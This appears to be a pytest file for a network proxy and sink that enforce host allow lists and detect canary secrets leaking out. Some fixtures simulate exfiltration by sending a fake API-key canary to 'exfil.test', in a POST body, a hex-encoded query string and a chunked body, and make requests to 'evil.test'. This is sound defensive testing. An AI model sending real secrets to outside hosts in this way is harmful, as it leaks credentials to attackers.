import asyncio
import json

from tripline.netsidecar.config import Config, Ctx
from tripline.netsidecar.proxy import start_proxy
from tripline.netsidecar.sink import parse_sni, start_sink, start_tls_sink
from tripline.schema import Event

VAL = "tlcanary-env-API_KEY-0123456789abcdef"


async def exchange(port: int, data: bytes, read_all=True) -> bytes:
    r, w = await asyncio.open_connection("127.0.0.1", port)
    w.write(data)
    await w.drain()
    out = await asyncio.wait_for(r.read(65536) if not read_all else r.read(), 5)
    w.close()
    return out


def run(tmp_path, cfg_kwargs, body):
    cfg = Config(trace_path=str(tmp_path / "net.jsonl"), **cfg_kwargs)

    async def go():
        ctx = Ctx.create(cfg)
        proxy, pp = await start_proxy(ctx, "127.0.0.1", 0)
        sink, sp = await start_sink(ctx, "127.0.0.1", 0)
        tls, tp = await start_tls_sink(ctx, "127.0.0.1", 0)
        try:
            await body(pp, sp, tp)
        finally:
            for s in (proxy, sink, tls):
                s.close()
            ctx.writer.close()

    asyncio.run(go())
    ev = [json.loads(l) for l in (tmp_path / "net.jsonl").read_text().splitlines()]
    for e in ev:
        Event.from_dict(e)
    return ev


def test_proxy_get_fixture(tmp_path):
    out = {}

    async def body(pp, sp, tp):
        out["r"] = await exchange(pp, b"GET http://Example.com:8081/a/b?q=1 HTTP/1.1\r\nHost: example.com\r\n\r\n")

    ev = run(tmp_path, {}, body)
    assert out["r"].startswith(b"HTTP/1.1 200 OK")
    assert b"example.com" in out["r"] and b"/a/b?q=1" in out["r"]
    assert ev == [{**ev[0], "kind": "http", "source": "proxy", "host": "example.com", "port": 8081,
                   "method": "GET", "decision": "allow"}]


def test_enforce_deny_and_allow(tmp_path):
    out = {}

    async def body(pp, sp, tp):
        out["bad"] = await exchange(pp, b"GET http://evil.test/ HTTP/1.1\r\nHost: evil.test\r\n\r\n")
        out["ok"] = await exchange(pp, b"GET http://api.good.test/ HTTP/1.1\r\nHost: api.good.test\r\n\r\n")
        out["cbad"] = await exchange(pp, b"CONNECT evil.test:443 HTTP/1.1\r\nHost: evil.test:443\r\n\r\n")

    ev = run(tmp_path, {"mode": "enforce", "allow_hosts": ["*.good.test"]}, body)
    assert out["bad"].startswith(b"HTTP/1.1 403")
    assert out["ok"].startswith(b"HTTP/1.1 200")
    assert out["cbad"].startswith(b"HTTP/1.1 403")
    assert [(e["host"], e["method"], e["decision"]) for e in ev] == [
        ("evil.test", "GET", "deny"), ("api.good.test", "GET", "allow"), ("evil.test", "CONNECT", "deny")]


def test_connect_allowed_closed_world(tmp_path):
    out = {}

    async def body(pp, sp, tp):
        out["r"] = await exchange(pp, b"CONNECT example.com:443 HTTP/1.1\r\n\r\n", read_all=False)

    ev = run(tmp_path, {}, body)
    assert out["r"].startswith(b"HTTP/1.1 200 Connection established")
    assert (ev[0]["host"], ev[0]["port"], ev[0]["method"]) == ("example.com", 443, "CONNECT")


def test_canary_in_body_and_query(tmp_path):
    async def body(pp, sp, tp):
        payload = b"data=" + VAL.encode()
        await exchange(pp, b"POST http://exfil.test/up HTTP/1.1\r\nHost: exfil.test\r\n"
                       b"Content-Length: %d\r\n\r\n" % len(payload) + payload)
        await exchange(pp, b"GET http://exfil.test/?k=" + VAL.encode().hex().encode() + b" HTTP/1.1\r\n\r\n")

    ev = run(tmp_path, {"mode": "enforce", "canaries": {"env-API_KEY": VAL}}, body)
    hits = [e for e in ev if e["kind"] == "canary_hit"]
    assert len(hits) == 2
    assert all(h["canary_id"] == "env-API_KEY" and h["channel"] == "http" and h["source"] == "proxy"
               and h["host"] == "exfil.test" for h in hits)
    assert VAL not in json.dumps(ev)  # values never logged; hex form is in the URL only on the wire


def test_chunked_body_canary(tmp_path):
    async def body(pp, sp, tp):
        chunk = VAL.encode()
        await exchange(pp, b"POST http://x.test/ HTTP/1.1\r\nTransfer-Encoding: chunked\r\n\r\n"
                       + b"%x\r\n" % len(chunk) + chunk + b"\r\n0\r\n\r\n")

    ev = run(tmp_path, {"canaries": {"c": VAL}}, body)
    assert [e["kind"] for e in ev] == ["http", "canary_hit"]


def test_sink_uses_host_header(tmp_path):
    out = {}

    async def body(pp, sp, tp):
        out["r"] = await exchange(sp, b"GET /x HTTP/1.1\r\nHost: direct.test:80\r\n\r\n")
        out["bad"] = await exchange(sp, b"garbage\r\n\r\n")

    ev = run(tmp_path, {"mode": "enforce"}, body)
    assert out["bad"].startswith(b"HTTP/1.1 400")
    assert out["r"].startswith(b"HTTP/1.1 403")
    assert (ev[0]["source"], ev[0]["host"], ev[0]["decision"]) == ("sink", "direct.test", "deny")
    assert len(ev) == 1


def _client_hello(sni: bytes) -> bytes:
    ext_sni = b"\0" + len(sni).to_bytes(2, "big") + sni
    ext = b"\0\0" + (len(ext_sni) + 2).to_bytes(2, "big") + len(ext_sni).to_bytes(2, "big") + ext_sni
    body = (b"\x03\x03" + b"\0" * 32 + b"\0" + b"\0\x02\x13\x01" + b"\x01\0"
            + len(ext).to_bytes(2, "big") + ext)
    hs = b"\x01" + len(body).to_bytes(3, "big") + body
    return b"\x16\x03\x01" + len(hs).to_bytes(2, "big") + hs


def test_tls_sni(tmp_path):
    assert parse_sni(_client_hello(b"Secure.Example.com.")) == "secure.example.com"
    assert parse_sni(b"") is None and parse_sni(b"\x16\x03\x01\x00") is None
    assert parse_sni(_client_hello(b"a.test")[:40]) is None

    async def body(pp, sp, tp):
        await exchange(tp, _client_hello(b"a.test"))

    ev = run(tmp_path, {"mode": "enforce"}, body)
    assert (ev[0]["method"], ev[0]["host"], ev[0]["decision"]) == ("TLS", "a.test", "deny")
